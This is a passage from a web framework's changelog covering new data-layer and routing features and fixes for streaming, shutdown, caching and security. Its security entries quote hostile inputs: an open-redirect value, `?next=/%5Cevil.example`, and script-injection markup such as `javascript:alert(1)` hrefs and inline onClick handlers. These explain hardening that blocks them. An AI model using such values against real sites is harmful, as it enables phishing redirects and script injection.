  A FUNCTION `onSubmit` is unchanged, field map included: a thrown refusal still populates only
  `submitError()`, because auto-applying its fields would silently change every form already
  written against it.

- **`createMutation`: the write half of the data layer.** A mutation is the thing a form, a
  button or a keypress submits to. Until now the framework owned reads - `cached`, loaders,
  `revalidate` - and left every application to rebuild the write side around a bare
  `await api.cart.add(item)`: the optimistic guess, the rollback, the invalidation and the
  pending state.

  `createMutation(write, { optimistic, invalidates })` returns `pending()`, `error()` and
  `run(input)`. The optimistic guess goes into the CACHE rather than beside one resource, which
  is the part that could not be built on top: measured before this existed, a header badge and a
  cart page reading the same `cached` family SPLIT during the optimistic window - the page
  showed the new number while the badge sat on the old one for the whole round trip, because a
  guess held in one component cannot leave that component. Both now move in the same frame.

  Guesses are LAYERS on the entry, so two writes in flight are two layers and one failing removes
  exactly its own. On success the guess is promoted into the entry and removed in one synchronous
  step, so nothing renders the confirmed value with its own guess still on top - the double count
  the hand-rolled shape produces between the refetch landing and the override being released. A
  refetch that is slow, or that fails, therefore cannot revert a change the server already took.
  `invalidates` defaults to whatever the guess patched, since omitting it is the mistake that
  silently leaves the screen stale.

  `run` does not reject for a failed write - it answers `{ ok: true, data }` or
  `{ ok: false, error }`, so a fire-and-forget `onClick` cannot become an unhandled rejection.
  Misuse still throws: a patch aimed at something other than a `cached` fetcher is a bug in the
  mutation, not a refusal by the server, and reporting it as an ordinary failure would hide it
  behind a retry button. Two limits are documented rather than papered over: a patch projection
  must be PURE, because it re-runs on every read and on every other run's failure; and guesses
  stack in CALL order while a server applies writes in COMPLETION order, so two concurrent writes
  that do not commute disagree until the revalidation lands.

- **`unauthorized()` and `forbidden()`: a guard can say WHICH refusal it means.** `return false`
  has always vetoed, and the server answered 403 for it, which is right for exactly one of the
  two cases. A signed-out visitor needs 401 so a client, a crawler or an edge cache can tell
  "authenticate and retry" from "never, for you". Both are sentinels in the same family as
  `redirect()` and `notFound()`; `false` keeps meaning 403. The server answers the status and
  server-renders the app's own blocked UI, with the protected component never constructed.

- **`router.state()`: the settled routing verdict.** `match` alone answers null for both an
  unknown URL and a denied one, which is why they used to render the same thing. `state()`
  returns `{ kind: 'match' }`, `{ kind: 'not-found' }` or `{ kind: 'blocked', status }`.
  `<Routes>` dispatches on it, so most applications need it only for a header badge, an
  analytics event or a sign-in prompt outside the routed region.

- **`notFound()`: a loader can declare that its content does not exist.** A route table can only
  answer "no such ROUTE" - whether `/users/42` has a user behind it is something only the loader
  knows, and its only channel was an ordinary throw, which is a server FAULT. So the commonest
  not-found in an application answered 500 to clients, crawlers and caches alike.

  `notFound()` is the second member of `redirect()`'s family and travels the same path: thrown
  from a loader, the server answers 404 instead of 500, and on the client it stays that level's
  loader error where `isNotFound()` tells it apart from a failure. Because the state belongs to
  the level that declared it, an ancestor layout keeps rendering and only the missing level shows
  its empty state. An ordinary throw is still a fault, so a bug does not become a 404.

- **`handleShutdownSignals` gains `beforeShutdown`, a hook that runs while connections are still
  live.** The only lifecycle hook was `beforeExit`, which runs after the drain has already
  finished - the wrong side for anything that needs the sockets to still be there. The
  documentation told applications to send WebSocket 1001 closes "from its own pre-shutdown hook",
  and no such hook existed, so detaching a socket server or flipping a readiness probe could not
  be wired through the documented path at all. The new hook is awaited before the drain begins,
  and its own failure is reported and then ignored, because a failed pre-stop must not leave the
  process holding its port.

- **Work units: any server-side unit of work can own the scope a request gets.**
  `runInWorkUnit(fn)` (from `@azerothjs/http`) runs `fn` with a fresh store scope and a
  cleanup registry, released when it settles - wrap a ws `onConnection` body, background
  regeneration, an app timer, a queue consumer. `createWorkUnitInterceptor(options?)`
  builds the constructor-supplied interceptor `@azerothjs/ws` (`intercept` on
  `ServerSocketOptions`/`attachWebSockets`) and `@azerothjs/cron` (`intercept` on
  `createScheduler`) now accept: each WebSocket application message and each cron run
  becomes one unit with its own cache scope - per-unit caching and single-flighting with
  zero cross-identity sharing, the same isolation HTTP requests already have. The
  optional `deadlineMs` bounds a unit that never settles: on fire the unit's cache scope
  is released and a timeout error reports through the host's reporter; the unit itself
  continues at the released scope, and its cleanups run at the eventual settle (reading a
  released cache - the timeout path cannot promise entry reads). ws's `onMessage` widens
  to `void | Promise<void>`, and an async handler's rejection now reaches the socket's
  `onError` path - wired or not - instead of the unhandled-rejection channel. Both host
  seams are structural types: ws and cron stay zero-dependency.

### Fixed

- **A deep link to an unknown URL got a JSON error instead of your 404 page.** `mountPages`
  registered every declared page path and then an asset fallback, so a URL matching no page and
  no file was answered by the asset handler as `application/json`. The page renderer already
  implements the other answer - render the app's own fallback UI at a real 404 - and the client
  router renders that same `<Routes fallback>` for the same URL, so the two modes disagreed
  about one state and the branch was simply unreachable.

  An unrouted request that ACCEPTS HTML now falls through to the renderer, so a browser
  navigation gets the app's 404 page with a 404 status. A missing image and an unrouted
  `fetch()` still get the JSON their callers can read, because the fall-through is negotiated on
  `Accept`. A client-rendered app gets its shell at a real 404 rather than a soft 404 at 200.

- **`npm start` ran the framework in development mode.** The server templates treat an unset
  `NODE_ENV` as production - the fail-safe default, so a deploy that forgot the variable does not
  put stack traces on the wire - while the runtime computes `DEV` from `NODE_ENV !== 'production'`
  and therefore ran dev warnings, dev checks and dev cost paths on that same deploy. Writing the
  variable into `.env` does not help and never could: the runtime latches the flag while modules
  evaluate, and `process.loadEnvFile()` runs afterwards, so the value reaches the app's config
  and never the runtime's. Only the process environment can, which the shipped Dockerfiles
  already set and `npm start` did not.

  `start` now runs `node --import ./src/deploy-env.ts`, a two-line launcher that sets
  `NODE_ENV` only when it is unset, so `azeroth dev`, a Dockerfile and a process manager all
  keep the mode they declared.

- **A render failure could reach nobody.** `mountPages` documents `console.error` as the default
  for `onError`, and the ISR path had it while both render paths used the observer only if one
  was supplied. An application that wired nothing therefore lost every render-time failure in
  silence, including a streamed boundary that rejected after the shell had flushed. All four
  paths now resolve the observer the same way.

- **The router guide's nested-layout example did not type-check.** It declared
  `props: { children?: unknown }`, which `<Outlet>` refuses. The repair - `MountNode` - is
  exported and always was; the example simply predated it. The guard that should have caught
  this could not: the harness that type-checks shipped examples passed a virtual file path, so
  module resolution had nothing above it, `azerothjs` never resolved, every imported type was
  `any`, and every cross-module error it exists to catch silently vanished. It now checks
  against a real path, as does a new harness over the complete `.azeroth` examples printed in
  the documentation.

- **A declared `routes.stream` producer failure reached stderr instead of your observer.**
  `register` built every SSE route without an `onError`, so `sse()` fell back to its own
  stderr notice - correct as a last resort, but it meant the framework's flagship streaming
  shape was the one place a real fault bypassed the app's configured observer. Declared stream
  routes now report through `AppOptions.onStreamError` like any other post-commit stream fault.

- **Added `onStreamError`: a streaming producer that failed after the headers were sent
  reported to nobody.** An SSE client dropped for
  falling `maxBufferedBytes` behind is deliberately excluded: ending its stream requires
  erroring it, which the kernel cannot distinguish from a producer dying, so the layer that
  knows now marks it as client-caused. Such a failure cannot become a status - the headers left long ago - so
  the consumer received a truncated body while the server recorded the 2xx it had already sent,
  and over h2c that truncation is byte-identical to a normal end, invisible on both sides. The
  new `AppOptions.onStreamError` receives the error and its request. It is deliberately NOT
  `onError`: that seam hands over a mapped `HttpError` carrying a status, and a committed
  stream has none left to map, so routing through it would mean fabricating a response that
  never existed. A throwing reporter is isolated, so it can take down neither the consumer's
  error propagation nor the request's teardown. Coverage is honest: this is a streaming
  `Response` the kernel monitors. An SSE stream closes cleanly on a producer rejection and
  reports through `sse()`'s own `onError`; a body the kernel could not monitor (the handler
  took its own reader) is still unreported.

- **A failing error observer could take the whole server down.** These sinks are consumer code
  the framework calls to TELL it something, so a failure has nowhere to go and must not
  propagate - but two shapes had to be contained and only one was. A SYNCHRONOUS throw inside a
  floating promise becomes an uncaughtException, whose default disposition exits the process; an
  `async` sink declared `void` rejects in a way a `try/catch` around the CALL never sees.
  Measured in a child process: a throwing `onStreamError` on a declared `routes.stream` route
  exited(1), taking every other live connection with it, and an async-rejecting one exited(1)
  through a seam whose synchronous throw was already guarded. Every reporting sink now goes
  through one isolation helper that normalizes both shapes - `onStreamError` at all three call
  sites, `sse()`'s own `onError`, and `onCleanupError`.

  A sweep for the same defect class then found two more, both in the node adapter and both
  outside any promise chain. `serve(app, { before })` - the connect-middleware seam the docs
  suggest for `vite.middlewares` - was invoked bare inside the `'request'` listener, so a
  throwing middleware exited the process and an `async` one did too, even after it had already
  called `next()` and the request had been answered normally. And a `WebHandler` whose
  `handle` throws SYNCHRONOUSLY never produces the promise the adapter's `.catch` guards, so
  that throw escaped the listener as well - through the one shape the comment calling it "the
  LAST line of defence for the process" could not see. Both now end in the same 500 the seam
  already used for `next(error)`. Measured: each killed the process deterministically and reset
  an unrelated request that was in flight at the time, while an identical throw one frame deeper
  was a clean 500 with the server alive.

- **A keep-alive connection accumulated one disconnect watch per request it served.** The
  watch was detached from the REQUEST's close, but on http1 a fully consumed IncomingMessage
  closes at the end of its body - long before a streaming response finishes - so a watch
  installed after that point was never detached at all. Measured over one raw keep-alive socket:
  32 socket listeners across 30 requests, with a MaxListenersExceededWarning at the eleventh,
  each holding a live AbortController and closure until the connection finally closed. It was
  never error-path-specific: a plain successful response counts as streaming, so the request
  root reads the signal there too, and a 200 control leaked identically. The watch is now
  released when the RESPONSE closes, which is the only event that bounds both the request and a
  body still being written - measured flat at 2 afterwards, with a control confirming a real
  client disconnect still aborts.

- **A route with no search schema typed its loader's query as unreadable.** The branch that
  hands back the raw query was guarded by `[Search] extends [never]`, but the default is
  `Record<string, never>`, which does not extend `never` - so the branch was unreachable and
  every query read on a schema-less route collapsed to nothing (`never`, or `undefined` under
  `noUncheckedIndexedAccess`). It failed silently rather than loudly: nothing errors at the
  read, it propagates into whatever the loader builds and poisons the handle's inferred data,
  while the runtime hands over the raw query all along. The guard now tests the VALUE type, which
  is empty for both the default and an explicit `never` and real for any declared schema, so a
  schema-less route reads its raw query again and a declared one still narrows.

- **The off-origin redirect refusal was bypassed by a backslash.** A URL parser folds a
  backslash to a slash in the authority position for a special scheme, so `/host`,
  `\host`, `/host` and `//host` all resolve to `host` exactly as `//host` does -
  but the classifier matched only on `//`, so every one of those spellings was judged an
  internal path while a browser navigated off-origin. Verified: all four resolve to a foreign
  origin with the refusal returning false. That made the documented
  `guard: ({ query }) => redirect(String(query.next))` idiom an open redirect via
  `?next=/%5Cevil.example`, through the boundary that exists to refuse exactly that, and it
  reached both the redirect Location and a `useHead` meta-refresh. Only the leading pair is
  folded, so an ordinary path or query carrying a backslash is unaffected.

- **An over-limit request body was recorded as a broken upload rather than as too large.**
  `destroy()` synchronously emits `'aborted'`, whose listener rejected first, so the honest
  `PayloadTooLargeError` lost a race with "the request body was not fully received" and the
  server's own log named a network fault that never happened. The rejection now precedes the
  destroy. Scope worth stating: on http1 the client receives no response either way, because the
  destroy resets the connection - this corrects what the SERVER records. On h2c the client does
  receive its 413, which is why the limit path deliberately does not reset the stream: doing so
  discards that response entirely, and silently.

- **On h2c, `request.signal` reported that the client had hung up on every SUCCESSFUL
  request.** `incoming.socket` is a per-stream proxy there rather than the connection, so its
  `close` fires on a normal end exactly as on a reset. Four things now read that value -
  `clientGone`, the log de-escalation of a 5xx, the `onStreamError` exclusions, and SSE's
  abort-to-end - so it mattered. h2 now takes the request's `'aborted'` event, which Node emits
  for a reset and skips for a clean finish; http1 keeps its socket-close path untouched, because
  on that transport the body-limit path's own `destroy()` emits `'aborted'` for a client that
  never left. The trade is stated in the code rather than hidden: a client that resets AFTER the
  response was written no longer aborts on h2, where http1 still does - a false positive on every
  successful request exchanged for a false negative on a request whose work was already finished.
  Nothing in the framework reads the signal that late.

- **On h2c the server never noticed a client disconnect, so every such request leaked and a
  graceful drain never returned.** `Http2ServerResponse` has no `destroyed` property at all -
  `'destroyed' in res` is false - so the adapter's liveness checks read as "still alive" on
  every h2c disconnect: a producer's `cancel()` never ran on ANY h2c path, and an RST_STREAM
  with NO_ERROR (what `fetch` with an `AbortController` and a browser navigating away actually
  send) left the write loop parked on a `drain` that could never arrive, so `request.signal`
  never aborted, the request root never settled, every `onWorkUnitCleanup` was held for the
  process lifetime, and `shutdown()` ran past its grace deadline - measured 5010ms against a
  300ms grace. Liveness is now read from the h2 stream, the backpressure wait watches the stream
  rather than the response (whose own close cannot arrive while the write side is parked), and a
  stream the client reset is destroyed so the drain can complete. Measured after: signal,
  cleanup, and producer cancel all at ~1ms on all three h2c disconnect shapes, with shutdown at
  1ms. http1 is unchanged.

- **A streaming source whose own `cancel()` rejected cost its request every cleanup.** A
  rollback that fails or a pool release that throws is ordinary code, but that rejection
  propagated out before teardown ran, so every `onWorkUnitCleanup` - the pooled connection, the
  transaction, the advisory lock - leaked for the process lifetime. Teardown now runs in a
  `finally`. The rejection still reaches whoever cancelled; it no longer takes the cleanups
  with it.

- **A streaming client's disconnect tore the request down while the producer was still
  unwinding.** Cancelling a response body resolves the in-flight read with `done: true` before
  the source's own `cancel()` runs, so the kernel's pull woke, called `close()` on a
  controller the consumer had already closed - throwing a `TypeError` manufactured out of an
  ordinary disconnect - and its catch then ran the request's cleanups immediately. Measured:
  teardown at 1ms against a source cancel finishing at 201ms. That inverts the guarantee the
  wrapper exists for, which is that teardown releasing a pooled connection, transaction, or lock
  must not fire while the stream is still pulling through it. The cancel branch now owns the
  settle when the body is cancelled WITHOUT the request also being aborted. This also clears the
  way for reporting genuine mid-stream producer faults, which previously could not be
  distinguished from this manufactured one.

  Known gap, stated because the change above does not reach it: over a real socket a client
  disconnect aborts `request.signal` at the same instant it cancels the body, and the request
  root's abort-as-settle listener still runs teardown immediately - measured at 6ms against a
  source whose own `cancel()` finished at 207ms. So on the socket path teardown can still
  precede a producer finishing its unwinding. Closing that requires the abort listener to wait
  for an in-flight source cancel, which is a separate change.

- **A streamed page that failed after the shell had flushed reported the failure to nobody.**
  `renderToStream` surfaces a Suspense boundary's rejection through its `onError`, and kit
  constructed it without one - so the client received a page missing a boundary while the server
  recorded a clean 200, the one shape no observability seam can see. It cannot be a status: the
  head left long before the failure. `PageRenderOptions` gains `onError`, `mountPages` wires
  it to the observer you already pass, and `KitErrorObserver`'s phase gains `'stream'`.

  MIGRATION: widening that union is a source-compatible change that can still fail at RUNTIME.
  An observer written as an exhaustive `switch (phase)` with a throwing `default` keeps
  compiling and starts throwing the first time a stream fails, and an observer's throw is
  reached on the unhappiest path there is. Check any exhaustive handling of `phase` before
  upgrading.

  Note
  the honest boundary: this covers kit's streamed SSR. A hand-rolled `new Response(stream)`
  whose producer throws mid-body is still unreported by the kernel, and routing SSE's producer
  failures (today stderr, via `sse()`'s default) to the app's observer is likewise still open.

- **An abandoned request was reported as a server fault.** A handler or loader that honours
  `request.signal` - the shape the router documents - rejects when the client disconnects, and
  that rejection mapped to a 500 like any other: measured, 20 of 20 abandoned requests produced
  an `onError` call and a 500 in `observe.onComplete`, which `logRequests` escalated to
  error level. A deployment that alerts on 5xx counts therefore read its page-abandon rate as
  its server error rate. The error observer now receives a third argument, `{ clientGone }`,
  and `logRequests` records an abandoned 5xx at info with `clientGone: true` instead of
  escalating it. Nothing is suppressed and no status changed: "aborted" does not prove the abort
  CAUSED the error - a handler's own timeout controller, a mutating call handed the request
  signal, and a graceful-shutdown drain all raise `AbortError` on an aborted request while
  being real faults - so the report still fires and the flag is there to classify it. The signal
  is read only on paths already failing, so an ordinary request never materializes it.

- **The server re-flattened the whole route table on every selection; it is now memoized per
  route array.** Every server-side selection paid one full flatten plus a `compilePath` per
  leaf - a warm ISR hit pays one (the guarded predicate runs before the cache read), an SSR
  render two, an ISR cold miss three - where the client flattens once at construction. Measured
  server CPU on a warm hit, transport included: at 41 leaves roughly 62us falls to 38us, and at
  251 leaves roughly 167us falls to 69us. Below about 40 leaves the gain is within noise, so
  this matters for real tables rather than small ones. The memo is TOP-LEVEL ONLY by
  construction: `flattenRoutes` itself is untouched, because a `children` array mounted under
  two parents is legal and a memo consulted inside the recursion would hand the second parent
  the first's chains, making `guardedMatch` answer about the wrong chain - an authorization
  bypass, not just wrong routing. **New invariant:** do not mutate a routes array after its
  first server-side selection. The memo keys on array identity, so a route appended afterwards
  is invisible, and it fails OPEN - a guard added late would not be seen. Build a new array
  instead; it simply misses the memo. `createRouter` deliberately still flattens per call,
  because `RouteMatch.matched` is public and mutable and reaching components through
  `useMatch()`.

- **Documented that open connections do NOT bound concurrent ISR renders.** A cold production
  outlives the request that started it, so a client that issues requests and drops each socket
  immediately buys far more work than one that waits: measured at a fixed 8 sockets over one
  second against a 60ms render, waiting yields 104 renders at peak concurrency 8 (its connection
  count), while dropping yields 1568 renders at peak concurrency 202. Edge rate limiting is
  therefore load-bearing for ISR rather than optional, and the kit README now says so with the
  numbers. No behaviour changed: cancelling an abandoned production was designed and rejected on
  measurement - on a cold path its output is what the next visitor gets served (aborting turns
  useful work into repeated work), and the loader fan-out is issued synchronously around 0.8ms
  while a socket reset is not observable until around 1.9ms, so no cancellation signal can
  prevent it.

- **Corrected a work-unit deadline doc that told operators a released scope was write-safe.**
  `createWorkUnitInterceptor({ deadlineMs })` documented that a unit continuing past its
  deadline gets "direct fetches, correct data". Measured, that holds only for a read STARTED
  AFTER the release; a read already IN FLIGHT resolves `undefined`, because releasing aborts
  the fetch and resolves its waiters - and that prompt, total resolution is what keeps teardown
  bounded, so it is deliberate rather than a bug. No behaviour changed, but if you set
  `deadlineMs` on a ws host, a unit that keeps running must not PERSIST on a value it read
  across the release. Fixing the cache instead was designed, reviewed, and rejected: it broke
  the boundedness the deadline exists for, and did not even close the hazard, since a
  revalidating entry would hand back stale data rather than `undefined`.

- **A malformed declaration could silently drop its value; the compiler now rejects the
  shape with a named, located error.** `state rows[] = [1, 2]` emitted
  `createSignal(undefined)` - the `[]` suffix is `form`-only per the grammar, TypeScript's
  error recovery ate the initializer, and nothing checked - and the same fate met any
  broken spelling between a declaration's name and its `=` (`store` and `derived`
  included, nested declarations in effect bodies and initializer arrows included). With
  type checking on (the default) these shapes already failed the build, but as a cryptic
  mapped syntax error; with `typeCheck: false` they shipped silently corrupted. Two rules
  now reject them everywhere the compiler runs (build, dev server, language server,
  eslint, `azeroth-tsc`): `azeroth/array-suffix` points at the brackets and at the
  `form NAME[]` / `state NAME = [...]` spellings, and `azeroth/malformed-declaration`
  fires when the declaration's parse fails to recover an initializer or recovers an
  artifact one - keyed on the parse outcome, so arrow types
  (`state cb: (e: Event) => void;`), markup-bearing values, and every other legal shape
  stay silent. The dev server surfaces the named
  finding ahead of the type check, and the misleading `constant-derived` hint no longer
  fires on a declaration the shape rules already flagged.

- **A refused value could still reach the browser through the compiled template.** The
  render-safety gate judges every value the runtime writers put in the document, but a
  STATIC tag or attribute is folded into a clone template that no runtime writer inspects
  - so one component source threw in server rendering and rendered on the client:
  `<a href="javascript:alert(1)">`, `<div onClick="alert(1)">` (a live inline handler),
  `<base href>`, `<iframe srcdoc>`, an executable `<script>`. In a `dom`-target build the
  gated branch is not emitted at all, so nothing judged those values in any mode. The same
  policy is now applied at BUILD time over exactly the values that fold - including
  constant-folded expressions such as `href={'javascript:' + x}`, which land in the same
  template - and the policy itself moved into `azerothjs/semantics` so the compiler and the
  runtime share one copy rather than restating it. Tag-awareness is preserved (an inline
  image `data:` URL still passes on `<img src>` and `<video poster>` while the same string
  is refused on `<a href>`), a `<script>` whose `type` is dynamic is left to the runtime
  gate that can resolve it, and `unsafeUrl(...)`/`unsafeTag(...)` are unaffected: they are
  expressions, never fold, and reach the runtime branded. One behavior change worth
  calling out for client-only builds: a static non-image `data:` URL in a URL attribute
  (`<link href="data:font/woff2;...">`) was already refused in server rendering and is now
  a build error everywhere - wrap it in `unsafeUrl(...)` if it is deliberate.

- **The DEV family registry no longer retains dynamic `cached()` names forever.** The
  hot-swap registry (family name to shared record) was an add-only map holding each
  family's fetcher closure and everything it captured, ungated by anything but DEV - so
  a per-tenant or per-request family name retained one closure per distinct name for the
  process lifetime. The registry now holds records weakly with a finalization reaper: a
  module-held family survives through its own fetcher (hot-swap semantics unchanged), a
  dropped dynamic name is collected, and the name re-registers cleanly afterward.

- **`bind:value={v} value="y"` on a host element compiled silently; it is now the
  collision the grammar always said it was.** The uniqueness rule's consequence - a
  `bind:p` claims its target key `p` - was enforced on components (`azeroth/duplicate-prop`)
  but not on host elements, so the static attribute baked into the cloned template and
  fought the binding, last writer winning silently. Host elements now claim the bind's
  target key too: `bind:value` + `value` (either order, any bind target) is
  `azeroth/duplicate-attr`, naming both writers. The audit of that fix closed two
  adjacent escapes sheltered by the same literalism: host attribute claims are now
  CASE-FOLDED (HTML parses host attribute names case-insensitively, so `value` and
  `VALUE` were always one parsed attribute - and `onMouseDown` + `onMousedown` attached
  two client listeners while string rendering silently kept one), and a static or bare
  `bind:` (`bind:value="lit"`, `bind:value`) is now `azeroth/bind-value` on hosts and
  components alike - it never bound, and on a host it baked a literal `bind:value`
  attribute into the document. The grammar's compositions are untouched: an authored
  `onInput` still composes with `bind:value`'s write-back, and `class:`/`style:`
  directives still merge with their base attribute. GRAMMAR.md's uniqueness section now
  states the claimed-name rule it always implied.

### Changed

- **The normative language documents no longer name a version train.** GRAMMAR.md
  declared itself normative "for the 1.x train" and STABILITY.md froze "the 1.x keyword
  set", two majors after that train ended - a frozen-set policy scoped to a dead train
  answers nothing about today's set. Both documents now state their rules per MAJOR
  TRAIN (the freeze, the shape rubric, and the ASCII identifier rule scope to the train
  the package version belongs to), so they cannot rot again at the next major; GRAMMAR's
  dangling cross-references to folded subsections are repaired. No rule changed.

- **`onRequestCleanup` is renamed to `onWorkUnitCleanup`.** A request is one kind of work
  unit, and the registry serves them all - a ws message, a cron run, a `runInWorkUnit`
  body - so the request-shaped name and its "outside a request" error were wrong the
  moment a unit registered teardown. Mechanical migration: rename the import; no alias
  ships. `setStoreScopeResolver` (internal) now REFUSES a second, different registrant
  loudly instead of silently replacing the first - a silent replacement permanently
  collapsed the first host's isolation; same-function re-registration is a no-op and
  `null` still uninstalls.

### Fixed

- **A render's head and styles now belong to a frame its host owns - closing the two ways
  the old shared frame could betray a response.** Head declarations and per-render css
  used to collect into module-level state keyed on a store scope, with drains that read
  whatever was armed last. Two measured consequences: a request that rendered without
  collecting could have its head - title, meta, private loader-derived values - served
  inside ANOTHER request's document by whoever drained next; and a streamed page whose
  Suspense boundary settled quickly LOST its own title, meta and styles, silently in
  production, because the continuation's cleanup could only name the shared scope and so
  wiped the main render's frame. Now a host constructs a frame (`createRenderFrame()`),
  passes it through the render options, and drains exactly that render's output - held
  before the render runs, still in hand when it throws, immune to interleaving; stream
  continuations write to internal frames that are always dropped (the head has already
  flushed), and the framework's own servers pass frames everywhere. The zero-argument
  `collectStyleSheet()`/head drains still work for a synchronous single-render host,
  byte-identically. Two zero-argument shapes change, both fail-closed with a dev
  diagnostic and NEITHER render's output ever cross-served: a host that renders twice
  before draining, and a host that declares head facts but only ever drains styles (the
  head drain is internal, so that is the only zero-argument drain a third-party host can
  reach) - its undrained head data makes the next render's seal drop both. And one benign
  divergence: a second zero-argument head drain now re-serves the SAME render's head
  while its styles are still undrained, where it previously returned empty - own data,
  same host. The app-wide stylesheet registry (`style { }`
  sections and module-load css templates) is always served regardless.

- **A head value the runtime could not represent failed the whole response - and could
  replace a real error with a `TypeError`.** Serializing the collected head runs inside
  the host's cleanup path, so a jsonLd block with a hole or a BigInt, or a non-string
  composed title, threw AFTER a perfect render and turned it into a 500; worse, a prior
  render's undrained head could convert a later request's genuine error into that
  `TypeError`. Every head serialization site now refuses by drop on both faces: the
  offending block or title is dropped with a dev diagnostic naming it, its siblings and
  their dedup identities are untouched, and the response proceeds. Dropping a broken
  title is correct, not merely safe - the head contract has a single empty-title owner,
  so an absent title falls back exactly as an undeclared one does.
- **`useHead()` on a server without a DOM killed the process.** Outside a server render,
  `useHead` armed its head-sweep microtask without ever checking that a `document` exists; the
  sweep then dereferenced `document.head` outside any catchable frame and exited the
  process with an error no application code could intercept. The environment is now
  validated first: with no document the call is a no-op with a dev diagnostic naming the
  remedy, and nothing is armed. Client and server-render behavior are unchanged.

- **A cache's lifetime is now decided by its scope, not by process flags - closing two
  server-side memory pins and making `retain` work everywhere.** Retention policy used to
  key on two process-wide proxies: the dev flag and a server latch set at the first
  render. Three consequences, each measured on real servers: in development, every
  request's data cache joined a registry that nothing ever pruned - one cache pinned
  forever per request on any server that never renders a page; in production, the same
  server armed a five-minute retention timer per unused entry whose closure pinned the
  entry AND its cache past request end; and on a server that HAD rendered, `retain` was
  silently ignored entirely - a streaming or SSE response's scope lives as long as its
  socket, and its entries accumulated without bound. Now: retention timers arm in every
  cache, so an entry nobody holds dies after its retain window wherever it lives; every
  scope-creating host - the http request root, `renderToString`, `renderToStream` -
  releases its scope's cache at scope end, AFTER its cleanup callbacks run - so
  cleanups still read the settled entries, and whatever they fetch is swept after them;
  the release is a latch, so late settles and detached readers cannot re-arm anything on
  a released cache, and reads that reach one degrade to plain uncached fetches with
  correct data; and the dev registry admits only the app-scope cache - the one the HMR
  invalidation walk actually serves. Two dev-mode honesty fixes ride along: the family
  re-registration log now says what the walk does ("app-scope entries invalidated"
  rather than claiming all of them), and re-registering a family with the SAME fetcher
  no longer severs the shared record - previously a later real code swap could refetch
  through the OLD code while the log claimed the entries were invalidated.
- **A client disconnecting a streamed page mid-boundary could crash the server.** A
  cancelled stream finalizes without marking itself closed, so a Suspense boundary
  settling after the cancel still rendered its continuation into the cancelled
  controller - an uncaught invalid-state error at process level. Continuations now stop
  at finalize; nothing renders, fetches, or enqueues for a client that is gone.

- **A bare `<Outlet />` passed every static check and then failed at runtime the moment the
  layout rendered.** The bare form compiles to a call that cannot reach the layout's `children`,
  so the router deliberately refuses it rather than render the page with the nested route content
  silently missing - but nothing refused it earlier: `azeroth check`, the build, the language
  server and the ESLint processor all accepted it, and the refusal surfaced only at
  runtime - in a server-rendered app, as a 500 on the first request. The compiler now reports
  `azeroth/outlet-bare` at the element itself - in component bodies, inside expression holes,
  and in module-scope markup alike - with the two working spellings in the message:
  `<Outlet children={ props.children } />` or
  `{ Outlet({ children: props.children }) }`. Every form that forwards children (a `children`
  prop, markup children, a spread) is unaffected, and the runtime refusal remains as the
  backstop for the spellings the rule deliberately leaves alone: dotted tags, aliased imports,
  and non-markup call sites. A module that imports its OWN `Outlet` from elsewhere is exempt
  entirely - the compiler honors that override, and a user component may accept a bare call.

- **The build-time type check cost one TypeScript Program rebuild per component outside the Vite
  root, dominating real builds - measured at 92% of a production build (24.0s against 1.9s with
  `typeCheck: false`) on an app with 18 in-root pages and 36 components in a linked workspace
  package.** The plugin primed only files under the project root, so every linked-package
  component joined the checker's root set mid-build and rebuilt the Program - 37 Programs for 54
  files. Builds now record what they compile and check it ONCE at the end of each build cycle:
  one Program over exactly the compiled files, wherever they live, with every type error reported
  together in a single failure - each finding carrying its `file:line:column` and its own code
  frame, which also means a build now surfaces ALL broken components at once instead of stopping
  at the first one reached. When the build is already failing to compile, type findings are
  surfaced as one warning instead (so the compile error stays the headline) and return as
  build-failing errors once compilation succeeds. The dev server is unchanged: it still checks
  inline at each transform for immediate feedback. Two comment-level claims were corrected in the
  same pass: the plugin no longer asserts that "no type-unsafe module reaches codegen" (the real
  guarantee is that a type error prevents that build cycle's output), and the option's
  "single-digit milliseconds" cost claim is now conditional on the mode instead of unconditional.

- **`Served.shutdown()` hung forever while a WebSocket (or any upgraded socket) was live, and
  `gracePeriodMs` did not bound it.** Node drops a socket from the HTTP server's connection
  tracking the moment it upgrades, so `closeAllConnections()` could never reach it, the grace
  timer was only armed when HTTP requests were in flight, and the drain waited on a socket
  nothing could close - a SIGTERM on a rolling deploy left the process alive until the
  orchestrator killed it, using exactly the wiring the docs recommend. The adapter now tracks
  every connection (via `'connection'` - deliberately never `'upgrade'`, whose mere presence
  as a listener would reroute Upgrade-flagged requests away from ordinary handling), gives
  in-flight responses their grace as before, then destroys whatever `closeAllConnections()`
  could not reach, immediately - a held WebSocket now costs milliseconds on restart, not the
  grace period, and the signal path reaches `exit(0)` in well under a second. Two boundaries
  are deliberate and documented: clients of destroyed sockets observe close code 1006 (send
  `close(1001)` per socket before shutdown for a clean goodbye - the ws `detach()` also
  destroys rather than closing), and **h2c is unchanged**: `Http2Server` has no
  `closeAllConnections`, so destroying its sessions would silently truncate live streams, and
  `serveH2c`'s drain still waits for open streams to finish. Also fixed on the way:
  `gracePeriodMs: Infinity` previously collapsed the grace to 1ms with a
  `TimeoutOverflowWarning` and cut in-flight responses; it now means what it says.

- **The fullstack scaffold's SSR config disabled the per-request data cache in every generated
  app.** The generated `application/vite.config.ts` inlined the whole `azerothjs` runtime into the
  SSR bundle (`ssr: { noExternal: true }`), while `@azerothjs/http` resolved a second copy from
  `node_modules`. The request scope was installed on one copy and read on the other, so every
  `cached()` read inside a route loader bypassed the cache and hit upstream - silently, in
  production, with the only warning DEV-gated and misdirected. The scaffold now externalises the
  runtime (`ssr: { noExternal: true, external: ['azerothjs'] }`), so the server process holds ONE
  instance; the server workspace already depends on `azerothjs`, so every deploy layout the
  template produces - including the Dockerfile's - already installs it and nothing new is
  required. Verified end to end: three reads of one key in one request cost one upstream call
  (previously three) while a second request still re-executes (the cache stays request-scoped),
  head management, hydration and streaming are unchanged, and a mismatched runtime now fails
  loudly at startup via the runtime-contract handshake instead of never being checked.
  **Existing apps generated from earlier versions should apply the same one-line change** to
  `application/vite.config.ts`; the symptom that tells you it applies is server-side `cached()`
  reads hitting upstream on every call. The tailwind overlay carries the same fix, plus the
  `/_image` dev-proxy entry it was missing relative to the base template.

- **A route config object reused under two parents served the first parent's data at the second
  parent's URL, and skipped the second parent's guards.** Route identity was the config OBJECT: the
  match compared the leaf route, so two positions sharing a leaf compared equal and the match never
  updated, and loader keys carried a per-object ordinal, so both positions shared one cache entry.
  Reusing a route object between two `children` arrays is ordinary configuration reuse, so a
